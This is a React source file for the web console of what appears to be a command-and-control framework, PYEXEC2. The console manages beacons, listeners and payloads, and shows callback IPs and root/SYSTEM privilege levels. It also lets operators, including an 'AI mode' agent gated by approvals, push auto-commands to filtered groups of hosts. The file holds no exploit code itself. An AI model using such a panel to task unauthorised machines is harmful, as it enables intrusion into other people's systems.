import React, { useCallback, useEffect, useLayoutEffect, useMemo, useRef, useState } from 'react'
import CodeMirror from '@uiw/react-codemirror'
import { python } from '@codemirror/lang-python'
import { oneDark } from '@codemirror/theme-one-dark'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import remarkBreaks from 'remark-breaks'
import { sha256FileInWorker } from './sha256'

const NAV = [
  ['overview', 'Beacon', '◈'],
  ['deploy', '监听与载荷', '◉'],
  ['files', '文件管理', '▣'],
  ['proxy', '代理管理', '⇄'],
  ['ai-agent', 'AI 模式', '⌁'],
  ['notebooks', '记事本与绘图', '▤'],
  ['approvals', '审批', '◷'],
  ['plugins', '插件', '⬡'],
  ['ai-guide', 'AI 教程', '✦'],
]

// Pages are mounted lazily on first visit and kept mounted afterwards so
// unsaved editor state survives switching to another page and back.
const KEEP_ALIVE_PAGE_IDS = ['overview', 'deploy', 'files', 'proxy', 'plugins', 'approvals', 'ai-guide', 'notebooks']
const LIST_PAGE_SIZES = [10, 20, 50, 100, 150, 200]
const DEFAULT_LIST_PAGE_SIZE = 50
const TUNNEL_WAIT_TIMEOUT_MS = 60000
const BEACON_MARKER_DEFAULT_COLOR = '#4b5563'
const BEACON_MARKER_STORAGE_KEY = 'pyexec_beacon_marker_colors_v1'
const BEACON_LAST_VISITED_KEY = 'pyexec_last_beacon_id'
const BEACON_MARKER_COLORS = [
  { name: '默认灰', value: '#4b5563' },
  { name: '黑色', value: '#111827' },
  { name: '红色', value: '#ef4444' },
  { name: '橙色', value: '#f97316' },
  { name: '黄色', value: '#eab308' },
  { name: '绿色', value: '#22c55e' },
  { name: '青色', value: '#06b6d4' },
  { name: '蓝色', value: '#3b82f6' },
  { name: '紫色', value: '#8b5cf6' },
  { name: '粉色', value: '#ec4899' },
  { name: '棕色', value: '#a16207' },
  { name: '白色', value: '#e5e7eb' },
]
function loadBeaconMarkerColors() {
  try {
    const parsed = JSON.parse(localStorage.getItem(BEACON_MARKER_STORAGE_KEY) || '{}')
    return parsed && typeof parsed === 'object' && !Array.isArray(parsed) ? parsed : {}
  } catch { return {} }
}

const AI_GUIDE_STORAGE_KEY = 'pyexec_ai_guide_template'
const AI_GUIDE_TEXT = `PYEXEC2 AI 操作手册

正在从服务端加载 AI 操作手册与自助帮助接口…`;

class ApprovalRequiredError extends Error {
  constructor(approval) {
    super(`需要审批：${approval?.id || ''}`)
    this.name = 'ApprovalRequiredError'
    this.approval = approval
  }
}

async function action(name, args = {}) {
  const res = await fetch('/api/action', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' },
    body: JSON.stringify({ action: name, args }),
  })
  if (res.status === 401) throw new Error('Token 无效或连接被拒绝')
  const data = await res.json()
  if (data.status === 'error') throw new Error(data.error || '操作失败')
  if (data.status === 'approval_required') throw new ApprovalRequiredError(data.approval)
  return data.data
}

const PYTHON_DRAFT_PREFIX = 'pyexec_python_draft_v1:'
const DEFAULT_PYTHON_SCRIPT = "import os\n\nprint('hello from', os.getcwd())\n"

function loadPythonDraft(beaconId) {
  try {
    const raw = localStorage.getItem(PYTHON_DRAFT_PREFIX + beaconId)
    if (raw) {
      const parsed = JSON.parse(raw)
      if (parsed && typeof parsed.script === 'string') {
        return { name: typeof parsed.name === 'string' && parsed.name.trim() ? parsed.name : 'script', script: parsed.script }
      }
    }
  } catch { /* ignore unavailable storage or malformed draft */ }
  return { name: 'script', script: DEFAULT_PYTHON_SCRIPT }
}

const PYTHON_EDITOR_EXTENSIONS = [python()]
const PYTHON_EDITOR_BASIC_SETUP = {
  lineNumbers: true,
  foldGutter: true,
  highlightActiveLine: true,
  bracketMatching: true,
  closeBrackets: true,
  autocompletion: true,
}

const PythonEditor = React.memo(function PythonEditor({ value, onChange, className = '', height = '600px' }) {
  return <div className={`code-editor ${className}`}>
    <CodeMirror
      value={value}
      height={height}
      theme={oneDark}
      extensions={PYTHON_EDITOR_EXTENSIONS}
      onChange={onChange}
      basicSetup={PYTHON_EDITOR_BASIC_SETUP}
    />
  </div>
})

function Banner({ text, tone = 'info' }) {
  return <div className={`banner ${tone}`}>{text}</div>
}

function useConfirm() {
  const [request, setRequest] = useState(null)
  const confirm = useCallback((message) => new Promise(resolve => setRequest({ message, resolve })), [])
  const answer = (value) => {
    if (request?.resolve) request.resolve(value)
    setRequest(null)
  }
  const modal = request ? <div className="modal-back" onClick={() => answer(false)}><div className="modal" onClick={e => e.stopPropagation()}><div className="modal-head"><div><div className="eyebrow">CONFIRM ACTION</div><h2>确认操作</h2><p className="micro">{request.message}</p></div></div><div className="modal-actions"><button className="ghost" onClick={() => answer(false)}>取消</button><button className="primary" onClick={() => answer(true)}>确认</button></div></div></div> : null
  return [confirm, modal]
}

function Panel({ title, eyebrow, right, children, className = '' }) {
  return <section className={`panel ${className}`}>
    <div className="panel-head"><div>{eyebrow && <div className="eyebrow">{eyebrow}</div>}<h2>{title}</h2></div>{right}</div>
    {children}
  </section>
}

async function copyText(text) {
  if (navigator.clipboard && window.isSecureContext) {
    try {
      await navigator.clipboard.writeText(text)
      return true
    } catch { /* fall through to legacy clipboard */ }
  }
  const area = document.createElement('textarea')
  area.value = text
  area.setAttribute('readonly', '')
  area.style.position = 'fixed'
  area.style.opacity = '0'
  area.style.pointerEvents = 'none'
  document.body.appendChild(area)
  area.select()
  area.setSelectionRange(0, area.value.length)
  let ok = false
  try { ok = document.execCommand('copy') } catch { ok = false }
  document.body.removeChild(area)
  return ok
}

function CopyButton({ text, children = '复制' }) {
  const [state, setState] = useState('idle')
  const copy = async () => {
    const ok = await copyText(String(text || ''))
    setState(ok ? 'copied' : 'failed')
    setTimeout(() => setState('idle'), 1800)
  }
  return <button className="ghost copy-button" onClick={copy}>{state === 'copied' ? '已复制' : state === 'failed' ? '复制失败' : children}</button>
}

function BeaconIdCopyButton({ beaconId }) {
  const [state, setState] = useState('idle')
  const copy = async (event) => {
    event?.stopPropagation?.()
    const ok = await copyText(String(beaconId || ''))
    setState(ok ? 'copied' : 'failed')
    setTimeout(() => setState('idle'), 1600)
  }
  const label = state === 'copied' ? '已复制' : state === 'failed' ? '复制失败' : '复制ID'
  return <button
    type="button"
    className={`link beacon-copy-id-button ${state}`}
    title={`复制 Beacon ID：${beaconId || '—'}`}
    onClick={copy}
    onKeyDown={e => e.stopPropagation()}
    onDragStart={e => e.stopPropagation()}
  >{label}</button>
}

function Status({ status }) {
  const s = String(status || 'unknown').toLowerCase()
  return <span className={`status ${s}`}>{status || 'unknown'}</span>
}

function splitServer(server) {
  try {
    const url = new URL(server || 'http://127.0.0.1:61324')
    return { scheme: url.protocol.replace(':', '') || 'http', host: url.hostname || '127.0.0.1', port: url.port || '61324' }
  } catch {
    return { scheme: 'http', host: '127.0.0.1', port: '61324' }
  }
}

function ConfigGate({ children }) {
  const [ready, setReady] = useState(false)
  const [connected, setConnected] = useState(false)
  const [scheme, setScheme] = useState('http')
  const [host, setHost] = useState('127.0.0.1')
  const [port, setPort] = useState('61324')
  const [token, setToken] = useState('')
  const [error, setError] = useState('')
  const [busy, setBusy] = useState(false)
  useEffect(() => {
    const nativeFetch = window.fetch.bind(window)
    const gatePrefix = () => {
      const segment = window.location.pathname.split('/').filter(Boolean)[0] || ''
      return segment ? `/${segment}` : ''
    }
    const rewriteUrl = (input) => {
      const prefix = gatePrefix()
      if (!prefix) return input
      if (typeof input === 'string' && input.startsWith('/api/')) return `${prefix}${input}`
      if (input instanceof URL && input.origin === window.location.origin && input.pathname.startsWith('/api/')) {
        return new URL(`${prefix}${input.pathname}${input.search}${input.hash}`, input.origin)
      }
      return input
    }
    const wrappedFetch = async (input, init) => {
      const target = rewriteUrl(input)
      const response = await nativeFetch(target, init)
      if (response.status === 401) {
        sessionStorage.removeItem('pyexec_token')
        setConnected(false)
        setToken('')
        setError('认证已失效：Token 或 Web 路径已更新，请使用最新 Web URL 和新 Token 重新连接。')
      }
      return response
    }
    window.fetch = wrappedFetch
    return () => { window.fetch = nativeFetch }
  }, [])
  useEffect(() => {
    fetch('/api/config').then(r => r.json()).then(c => {
      const parsed = splitServer(c.server)
      setScheme(parsed.scheme); setHost(parsed.host); setPort(parsed.port)
      const savedToken = sessionStorage.getItem('pyexec_token') || ''
      if (savedToken) setToken(savedToken)
      setReady(true)
    }).catch(e => { setError(e.message); setReady(true) })
  }, [])
  useEffect(() => {
    if (!connected) return
    let cancelled = false
    const checkSession = async () => {
      if (cancelled || !isDocumentVisible()) return
      try {
        const currentToken = sessionStorage.getItem('pyexec_token') || ''
        if (!currentToken) {
          setConnected(false)
          setToken('')
          setError('认证已失效：请重新输入最新 Human Token 连接控制面。')
          return
        }
        const res = await fetch('/api/session', { headers: { 'X-Client-Key': currentToken } })
        if (!cancelled && res.status === 401) {
          sessionStorage.removeItem('pyexec_token')
          setConnected(false)
          setToken('')
          setError('认证已失效：Token 或 Web 路径已更新，请使用最新 Web URL 和新 Token 重新连接。')
        }
      } catch { /* keep current session on transient local/control network errors */ }
    }
    const timer = setInterval(checkSession, 10000)
    const onVisible = () => { if (isDocumentVisible()) void checkSession() }
    document.addEventListener('visibilitychange', onVisible)
    return () => {
      cancelled = true
      clearInterval(timer)
      document.removeEventListener('visibilitychange', onVisible)
    }
  }, [connected])
  const connect = async (event) => {
    event.preventDefault()
    setError(''); setBusy(true)
    const server = `${scheme}://${host.trim()}:${port.trim()}`
    try {
      const check = await fetch('/api/connect', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ server, token }),
      })
      const result = await check.json().catch(() => ({}))
      if (check.status === 401) throw new Error('Token 无效或认证失败')
      if (!check.ok) throw new Error(result.error || `连接失败：HTTP ${check.status}`)
      if (!result.ok) throw new Error(result.error || '连接失败')
      const saved = await fetch('/api/config', {
        method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Client-Key': token },
        body: JSON.stringify({ server, token }),
      })
      const savedResult = await saved.json().catch(() => ({}))
      if (saved.status === 401) throw new Error('本地配置保存失败：Token 校验未通过')
      if (!saved.ok || !savedResult.ok) throw new Error(savedResult.error || `本地配置保存失败：HTTP ${saved.status}`)
      sessionStorage.setItem('pyexec_token', token)
      setConnected(true)
    } catch (err) { setError(err.message) } finally { setBusy(false) }
  }
  if (!ready) return <div className="config-gate"><div className="loader">正在读取本地客户端配置…</div></div>
  if (connected) return children
  return <div className="config-gate connect-gate">
    <form className="connect-form" onSubmit={connect}>
      <div className="connect-brand"><div className="brand-mark"><span>P</span><i /></div><div><strong>PYEXEC2</strong><small>SECURE LINK TERMINAL</small></div></div>
      <div className="eyebrow">LOCAL CLIENT / CONTROL LINK</div>
      <h1>建立控制链路</h1>
      <p className="dim">Web 界面仅在本地客户端运行。输入服务端 IP、端口和 Human Token，验证通过后才进入驾驶舱。</p>
      <div className="connect-fields">
        <label>协议<select value={scheme} onChange={e => setScheme(e.target.value)}><option value="http">HTTP</option><option value="https">HTTPS</option></select></label>
        <label>服务端 IP / 主机<input value={host} onChange={e => setHost(e.target.value)} placeholder="192.0.2.10" autoFocus /></label>
        <label>端口<input value={port} onChange={e => setPort(e.target.value)} placeholder="61324" /></label>
      </div>
      <label>Token<input type="password" value={token} onChange={e => setToken(e.target.value)} placeholder="Human / AI / AI Approval Token" /></label>
      {error && <div className="banner error">{error}</div>}
      <button className="primary" disabled={busy}>{busy ? '验证连接中…' : '连接控制面'}</button>
      <div className="connect-hint">本地客户端 → {scheme}://{host || 'host'}:{port || 'port'} · UI 不会由服务端提供</div>
    </form>
  </div>
}

function CockpitHud({ beacons, taskSummary, listeners, approvalSummary, status }) {
  const online = beacons.filter(b => b.status === 'online').length
  const activeTasks = Number(taskSummary?.active || 0)
  const totalTasks = Number(taskSummary?.total || 0)
  const listening = listeners.filter(l => l.status === 'listening').length
  const pending = Number(approvalSummary?.pending || 0)
  const fleetPct = beacons.length ? Math.round(online / beacons.length * 100) : 0
  const taskPct = totalTasks ? Math.round(activeTasks / totalTasks * 100) : 0
  const listenerPct = listeners.length ? Math.round(listening / listeners.length * 100) : 0
  return <section className="cockpit-hud">
    <div className="radar-module">
      <div className="radar"><span className="radar-sweep" /><i className="blip b1" /><i className="blip b2" /><i className="blip b3" /><i className="blip b4" /></div>
      <div className="radar-copy"><span>TACTICAL LINK</span><strong>{online} ONLINE</strong><small>{beacons.length} BEACONS · {listening} LISTENERS</small></div>
    </div>
    <div className="hud-gauges">
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': fleetPct }}><span>{fleetPct}%</span></div><small>FLEET UPLINK</small></div>
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': listenerPct }}><span>{listenerPct}%</span></div><small>TRANSPORT</small></div>
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': taskPct }}><span>{taskPct}%</span></div><small>TASK LOAD</small></div>
    </div>
    <div className="hud-status">
      <div><span>SYS STATUS</span><strong className="hud-ok">NOMINAL</strong></div>
      <div><span>APPROVAL GATE</span><strong className={pending ? 'hud-warn' : 'hud-ok'}>{pending ? `${pending} PENDING` : 'CLEAR'}</strong></div>
      <div><span>COMMAND MODE</span><strong>{approvalModeHudLabel(status?.approval_mode)}</strong></div>
      <div><span>ENCRYPTION</span><strong className="hud-ok">AEAD ACTIVE</strong></div>
    </div>
  </section>
}

function buildPageButtonItems(pageCount, currentPage, prefix = 'pg') {
  if (pageCount <= 7) {
    return Array.from({ length: pageCount }, (_, index) => ({ type: 'page', page: index + 1, key: `${prefix}-${index + 1}` }))
  }
  const wanted = new Set([1, pageCount, currentPage - 2, currentPage - 1, currentPage, currentPage + 1, currentPage + 2])
  const pages = [...wanted].filter(page => page >= 1 && page <= pageCount).sort((a, b) => a - b)
  const items = []
  pages.forEach((page, index) => {
    if (index > 0 && page - pages[index - 1] > 1) items.push({ type: 'gap', key: `${prefix}-gap-${page}` })
    items.push({ type: 'page', page, key: `${prefix}-${page}` })
  })
  return items
}

function ListPagination({ currentPage, pageCount, pageSize, onPageSizeChange, pageInput, onPageInputChange, onJump, onPageChange, summary, className = '', unit = '条' }) {
  const safeCount = Math.max(1, Number(pageCount) || 1)
  const safePage = Math.min(Math.max(1, Number(currentPage) || 1), safeCount)
  const items = buildPageButtonItems(safeCount, safePage)
  return <div className={`access-pagination ${className}`.trim()}>
    <div className="access-page-summary">{summary}</div>
    <label className="access-page-size">每页<select value={pageSize} onChange={e => onPageSizeChange(Number(e.target.value))}>{LIST_PAGE_SIZES.map(size => <option value={size} key={size}>{size}</option>)}</select>{unit}</label>
    <div className="access-page-nav">
      <button className="access-page-btn" onClick={() => onPageChange(Math.max(1, safePage - 1))} disabled={safePage <= 1}>上一页</button>
      {items.map(item => item.type === 'gap'
        ? <span className="access-page-gap" key={item.key}>…</span>
        : <button key={item.key} className={`access-page-btn ${item.page === safePage ? 'active' : ''}`} onClick={() => onPageChange(item.page)}>{item.page}</button>)}
      <button className="access-page-btn" onClick={() => onPageChange(Math.min(safeCount, safePage + 1))} disabled={safePage >= safeCount}>下一页</button>
    </div>
    <div className="access-page-jump">
      <span>跳至</span>
      <input type="number" min="1" max={safeCount} value={pageInput} onChange={e => onPageInputChange(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); onJump(pageInput) } }} />
      <button className="access-page-btn" onClick={() => onJump(pageInput)}>跳转</button>
    </div>
  </div>
}

const BEACON_PRIVILEGE_FILTER_OPTIONS = [
  ['all', '全部权限'],
  ['user', '普通用户'],
  ['root', 'root'],
  ['administrator', '管理员'],
  ['system', 'SYSTEM'],
]

const AUTO_PRIVILEGE_OPTIONS = [
  ['all', '全部权限'],
  ['user', '普通用户'],
  ['privileged', '高权限（root / Administrator / SYSTEM）'],
  ['root', '仅 root'],
  ['administrator', '仅 Administrator'],
  ['system', '仅 SYSTEM'],
]

const GROUP_COLOR_FILTER_OPTIONS = [
  ['all', '全部颜色'],
  ['default', '默认灰'],
  ...BEACON_MARKER_COLORS.filter(item => item.value.toLowerCase() !== BEACON_MARKER_DEFAULT_COLOR.toLowerCase()).map(item => [item.value, item.name]),
  ['custom', '自定义颜色'],
]

const EMPTY_GROUP_LIST_FILTERS = { hostname: '', username: '', platform: 'all', privilege: 'all', status: 'all', color: 'all' }

function beaconPrivilegeLevel(beacon) {
  const raw = String(beacon?.privilege_level || beacon?.privilege || '').trim().toLowerCase()
  if (['user', 'normal', '普通用户'].includes(raw)) return 'user'
  if (raw === 'root') return 'root'
  if (['administrator', 'admin'].includes(raw)) return 'administrator'
  if (raw === 'system') return 'system'
  const platform = String(beacon?.platform || '').trim().toLowerCase()
  const username = String(beacon?.username || '').trim()
  const low = username.toLowerCase()
  if (platform === 'windows') {
    if (['system', 'nt authority\\system', 'localsystem', 'local system'].includes(low) || low.endsWith('\\system')) return 'system'
    if (['administrator', 'admin'].includes(low) || low.endsWith('\\administrator')) return 'administrator'
    if (beacon?.is_admin === true) return 'administrator'
    return 'user'
  }
  if (low === 'root' || String(beacon?.uid ?? beacon?.euid ?? '') === '0' || beacon?.is_admin === true) return 'root'
  return 'user'
}

function beaconPrivilegeLabel(level) {
  return ({ user: '普通用户', root: 'root', administrator: '管理员', system: 'SYSTEM' })[level] || level || '—'
}

function beaconMatchesGroupFilters(beacon, filters, colorFor) {
  if (!beacon) return false
  const query = filters || EMPTY_GROUP_LIST_FILTERS
  const hostname = String(beacon.hostname || '').toLowerCase()
  const username = String(beacon.username || '').toLowerCase()
  if (query.hostname.trim() && !hostname.includes(query.hostname.trim().toLowerCase())) return false
  if (query.username.trim() && !username.includes(query.username.trim().toLowerCase())) return false
  const platform = String(beacon.platform || '').toLowerCase()
  if (query.platform !== 'all' && platform !== query.platform) return false
  if (query.privilege !== 'all' && beaconPrivilegeLevel(beacon) !== query.privilege) return false
  if (query.status !== 'all') {
    const online = String(beacon.status || '').toLowerCase() === 'online'
    if ((query.status === 'online') !== online) return false
  }
  if (query.color !== 'all') {
    const current = String(colorFor?.(beacon.id) || BEACON_MARKER_DEFAULT_COLOR).toLowerCase()
    if (query.color === 'default') {
      if (current !== BEACON_MARKER_DEFAULT_COLOR.toLowerCase()) return false
    } else if (query.color === 'custom') {
      if (BEACON_MARKER_COLORS.some(item => item.value.toLowerCase() === current)) return false
    } else if (current !== String(query.color).toLowerCase()) {
      return false
    }
  }
  return true
}

function autoFilterStateFromTask(task) {
  const raw = task?.filters || {}
  const asList = (value, fallback) => {
    if (Array.isArray(value)) return value.map(item => String(item || '').trim()).filter(Boolean)
    if (value !== undefined && value !== null && String(value).trim()) return String(value).split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
    if (fallback !== undefined) return asList(fallback)
    return []
  }
  const platforms = asList(raw.platforms, raw.platform).map(item => item.toLowerCase())
  const privileges = asList(raw.privileges, raw.privilege).map(item => item.toLowerCase())
  let privilege = 'all'
  if (privileges.length) {
    const high = ['root', 'administrator', 'system']
    if (privileges.length === 3 && high.every(item => privileges.includes(item))) privilege = 'privileged'
    else if (privileges.length === 1 && ['user', ...high].includes(privileges[0])) privilege = privileges[0]
    else privilege = 'privileged'
  }
  const protocols = asList(raw.protocols, raw.protocol).map(item => item.toLowerCase())
  return {
    platform: platforms.length === 1 ? platforms[0] : 'all',
    privilege,
    username: asList(raw.usernames, raw.username).join(', '),
    hostname: asList(raw.hostnames, raw.hostname).join(', '),
    protocol: protocols.length === 1 ? protocols[0] : 'all',
  }
}

function autoFilterPayload(filters) {
  const raw = filters || {}
  const out = {}
  const splitPatterns = (value) => String(value || '').split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
  if (raw.platform && raw.platform !== 'all') out.platforms = [raw.platform]
  if (raw.privilege && raw.privilege !== 'all') {
    out.privileges = raw.privilege === 'privileged' ? ['root', 'administrator', 'system'] : [raw.privilege]
  }
  const usernames = splitPatterns(raw.username)
  if (usernames.length) out.usernames = usernames
  const hostnames = splitPatterns(raw.hostname)
  if (hostnames.length) out.hostnames = hostnames
  if (raw.protocol && raw.protocol !== 'all') out.protocols = [raw.protocol]
  return out
}

function emptyAutoCommandRow() {
  return { command: '', filters: { platform: 'all', privilege: 'all', username: '', hostname: '', protocol: 'all' } }
}

function BeaconDualList({ side, title, items, selectedIds, colorFor, onAdd, onRemove, onSetColor }) {
  const [filters, setFilters] = useState(EMPTY_GROUP_LIST_FILTERS)
  const [page, setPage] = useState(1)
  const [pageSize, setPageSize] = useState(DEFAULT_LIST_PAGE_SIZE)
  const [pageInput, setPageInput] = useState('1')
  const selectedSet = useMemo(() => new Set(selectedIds || []), [selectedIds])
  const filteredItems = useMemo(
    () => (items || []).filter(beacon => beaconMatchesGroupFilters(beacon, filters, colorFor)),
    [items, filters, colorFor],
  )
  const pageCount = Math.max(1, Math.ceil(filteredItems.length / pageSize))
  const currentPage = Math.min(Math.max(1, page), pageCount)
  const pagedItems = filteredItems.slice((currentPage - 1) * pageSize, currentPage * pageSize)
  const jumpPage = (value) => {
    const parsed = Math.floor(Number(value))
    if (!Number.isFinite(parsed)) return
    setPage(Math.min(Math.max(1, parsed), pageCount))
  }
  useEffect(() => { setPage(1) }, [filters, pageSize])
  useEffect(() => { if (page !== currentPage) setPage(currentPage) }, [page, currentPage])
  useEffect(() => { setPageInput(String(currentPage)) }, [currentPage])
  const filtersDirty = JSON.stringify(filters) !== JSON.stringify(EMPTY_GROUP_LIST_FILTERS)
  const updateFilter = (key, value) => setFilters(prev => ({ ...prev, [key]: value }))
  const emptyMessage = !items?.length
    ? (side === 'candidate' ? '没有可加入分组的 Beacon。' : '当前分组还没有成员。')
    : '没有符合筛选条件的 Beacon。'
  return <section className={`group-list-panel group-list-panel-${side}`}>
    <div className="group-list-panel-head">
      <div><div className="eyebrow">{side === 'candidate' ? 'CANDIDATES' : 'CURRENT MEMBERS'}</div><h3>{title}<small>{filteredItems.length}/{items?.length || 0}</small></h3></div>
      <button type="button" className="ghost" onClick={() => setFilters(EMPTY_GROUP_LIST_FILTERS)} disabled={!filtersDirty}>清空筛选</button>
    </div>
    <div className="group-list-filters">
      <input value={filters.hostname} onChange={e => updateFilter('hostname', e.target.value)} placeholder="筛选主机名" aria-label={`${title}筛选主机名`} />
      <input value={filters.username} onChange={e => updateFilter('username', e.target.value)} placeholder="筛选用户名" aria-label={`${title}筛选用户名`} />
      <select value={filters.platform} onChange={e => updateFilter('platform', e.target.value)} aria-label={`${title}筛选平台`}><option value="all">全部平台</option><option value="linux">Linux</option><option value="windows">Windows</option></select>
      <select value={filters.privilege} onChange={e => updateFilter('privilege', e.target.value)} aria-label={`${title}筛选权限`}>{BEACON_PRIVILEGE_FILTER_OPTIONS.map(([value, label]) => <option key={value} value={value}>{label}</option>)}</select>
      <select value={filters.status} onChange={e => updateFilter('status', e.target.value)} aria-label={`${title}筛选状态`}><option value="all">全部状态</option><option value="online">在线</option><option value="offline">离线</option></select>
      <select value={filters.color} onChange={e => updateFilter('color', e.target.value)} aria-label={`${title}筛选颜色`}>{GROUP_COLOR_FILTER_OPTIONS.map(([value, label]) => <option key={value} value={value}>{label}</option>)}</select>
    </div>
    <div className="group-dual-table-wrap">
      <div className="table group-dual-table">
        <div className="tr th"><span>颜色</span><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连 IP</span><span>平台</span><span>权限</span><span>状态</span><span>操作</span></div>
        {pagedItems.map(beacon => {
          const selected = selectedSet.has(beacon.id)
          const level = beaconPrivilegeLevel(beacon)
          return <div className={`tr group-dual-row ${selected && side === 'candidate' ? 'already-member' : ''}`} key={beacon.id}>
            <span className="group-color-cell"><button type="button" className="beacon-color-swatch" style={{ backgroundColor: colorFor?.(beacon.id) || BEACON_MARKER_DEFAULT_COLOR }} title="点击修改标记颜色" aria-label={`修改 ${beacon.hostname || beacon.id} 的标记颜色`} onClick={() => onSetColor?.(beacon)} onKeyDown={e => e.stopPropagation()} onDragStart={e => e.stopPropagation()} /></span>
            <span className="group-host-cell" title={beacon.note ? `${beacon.hostname || beacon.id} · ${beacon.note}` : (beacon.hostname || beacon.id)}>{beacon.hostname || beacon.id}</span>
            <span className="mono beacon-id" title={beacon.id}>{beacon.id}</span>
            <span>{beacon.username || '—'}</span>
            <span className="mono">{beacon.remote_ip || beacon.client_ip || '—'}</span>
            <span>{beacon.platform || '—'}</span>
            <span><span className={`privilege-badge privilege-${level}`}>{beaconPrivilegeLabel(level)}</span></span>
            <span><Status status={beacon.status} /></span>
            <span className="quick-buttons">
              {side === 'candidate'
                ? (selected ? <button type="button" className="link" disabled>已加入</button> : <button type="button" className="link" onClick={() => onAdd?.(beacon.id)}>添加</button>)
                : <button type="button" className="link danger" onClick={() => onRemove?.(beacon.id)}>移除</button>}
            </span>
          </div>
        })}
        {!pagedItems.length && <div className="empty">{emptyMessage}</div>}
      </div>
    </div>
    <ListPagination
      className="group-dual-pagination"
      unit="个"
      currentPage={currentPage}
      pageCount={pageCount}
      pageSize={pageSize}
      onPageSizeChange={setPageSize}
      pageInput={pageInput}
      onPageInputChange={setPageInput}
      onJump={jumpPage}
      onPageChange={setPage}
      summary={<>第 <strong>{currentPage}</strong> / {pageCount} 页 · 共 {filteredItems.length} 个 · 本页 {pagedItems.length} 个</>}
    />
  </section>
}

function Overview({ status, beacons, groups, globalAuto, defaultGroup, taskSummary, listeners, approvalSummary, openBeacon, activeBeaconId, refresh }) {
  const [showStashed, setShowStashed] = useState(false)
  const [dragBeaconId, setDragBeaconId] = useState('')
  const [dragOverBeaconId, setDragOverBeaconId] = useState('')
  const [noteTarget, setNoteTarget] = useState(null)
  const [noteText, setNoteText] = useState('')
  const [noteBusy, setNoteBusy] = useState(false)
  const [noteError, setNoteError] = useState('')
  const [fleetMsg, setFleetMsg] = useState('')
  const [groupFilter, setGroupFilter] = useState('all')
  const [selectedGroupId, setSelectedGroupId] = useState('')
  const [creatingGroup, setCreatingGroup] = useState(false)
  const [groupName, setGroupName] = useState('')
  const [groupBeaconIds, setGroupBeaconIds] = useState([])
  const [groupBatchText, setGroupBatchText] = useState('')
  const [groupMsg, setGroupMsg] = useState('')
  const [globalRows, setGlobalRows] = useState([])
  const [globalRowsDirty, setGlobalRowsDirty] = useState(false)
  const [globalMsg, setGlobalMsg] = useState('')
  const [defaultGroupId, setDefaultGroupId] = useState(defaultGroup?.group_id || '')
  const [dragIndex, setDragIndex] = useState(-1)
  const [beaconColors, setBeaconColors] = useState(loadBeaconMarkerColors)
  const [colorTarget, setColorTarget] = useState(null)
  const [beaconPage, setBeaconPage] = useState(1)
  const [beaconPageSize, setBeaconPageSize] = useState(DEFAULT_LIST_PAGE_SIZE)
  const [beaconPageInput, setBeaconPageInput] = useState('1')
  const pageRef = useRef(null)
  const beaconColor = useCallback((id) => beaconColors[id] || BEACON_MARKER_DEFAULT_COLOR, [beaconColors])
  const setBeaconColor = (id, color) => setBeaconColors(prev => ({ ...prev, [id]: color }))
  const resetBeaconColor = (id) => setBeaconColors(prev => { const next = { ...prev }; delete next[id]; return next })
  useEffect(() => {
    try { localStorage.setItem(BEACON_MARKER_STORAGE_KEY, JSON.stringify(beaconColors)) } catch { /* localStorage may be unavailable */ }
  }, [beaconColors])
  const pageScrollRef = useRef(0)
  const activeGroup = groups.find(g => g.id === groupFilter)
  const visibleBeacons = beacons.filter(b => !b.stashed && (groupFilter === 'all' || activeGroup?.beacon_ids?.includes(b.id)))
  const stashedBeacons = beacons.filter(b => b.stashed)
  const activeBeaconList = showStashed ? stashedBeacons : visibleBeacons
  const beaconPageCount = Math.max(1, Math.ceil(activeBeaconList.length / beaconPageSize))
  const beaconCurrentPage = Math.min(Math.max(1, beaconPage), beaconPageCount)
  const pagedBeaconList = activeBeaconList.slice((beaconCurrentPage - 1) * beaconPageSize, beaconCurrentPage * beaconPageSize)
  const pagedVisibleBeacons = showStashed ? [] : pagedBeaconList
  const pagedStashedBeacons = showStashed ? pagedBeaconList : []
  const jumpBeaconPage = (value) => {
    const parsed = Math.floor(Number(value))
    if (!Number.isFinite(parsed)) return
    setBeaconPage(Math.min(Math.max(1, parsed), beaconPageCount))
  }
  useEffect(() => { setBeaconPage(1) }, [groupFilter, showStashed, beaconPageSize])
  useEffect(() => { if (beaconPage !== beaconCurrentPage) setBeaconPage(beaconCurrentPage) }, [beaconPage, beaconCurrentPage])
  useEffect(() => { setBeaconPageInput(String(beaconCurrentPage)) }, [beaconCurrentPage])
  const heartbeatAgo = (value) => {
    if (!value) return '—'
    const timestamp = Date.parse(value)
    if (Number.isNaN(timestamp)) return '—'
    const seconds = Math.max(0, Math.floor((Date.now() - timestamp) / 1000))
    if (seconds < 5) return '刚刚'
    if (seconds < 60) return `${seconds} 秒前`
    if (seconds < 3600) return `${Math.floor(seconds / 60)} 分钟前`
    if (seconds < 86400) return `${Math.floor(seconds / 3600)} 小时前`
    return `${Math.floor(seconds / 86400)} 天前`
  }

  useLayoutEffect(() => {
    const page = pageRef.current
    if (!page) return
    if (Math.abs(page.scrollTop - pageScrollRef.current) > 1) page.scrollTop = pageScrollRef.current
  }, [beacons, groups, globalAuto, taskSummary, listeners, approvalSummary, status])
  const onPageScroll = (event) => { pageScrollRef.current = event.currentTarget.scrollTop }

  const loadGroupEditor = (group) => {
    setCreatingGroup(false)
    setSelectedGroupId(group?.id || '')
    setGroupName(group?.name || '')
    setGroupBeaconIds(group?.beacon_ids || [])
    setGroupBatchText((group?.batch_tasks || group?.auto_tasks || []).map(t => t.command || t.plugin).join('\n'))
    setGroupMsg('')
  }
  const startNewGroup = () => {
    setCreatingGroup(true)
    setSelectedGroupId('')
    setGroupName('新分组')
    setGroupBeaconIds([])
    setGroupBatchText('')
    setGroupMsg('')
  }
  useEffect(() => {
    if (!selectedGroupId && groups.length && !creatingGroup) loadGroupEditor(groups[0])
  }, [groups, selectedGroupId, creatingGroup])
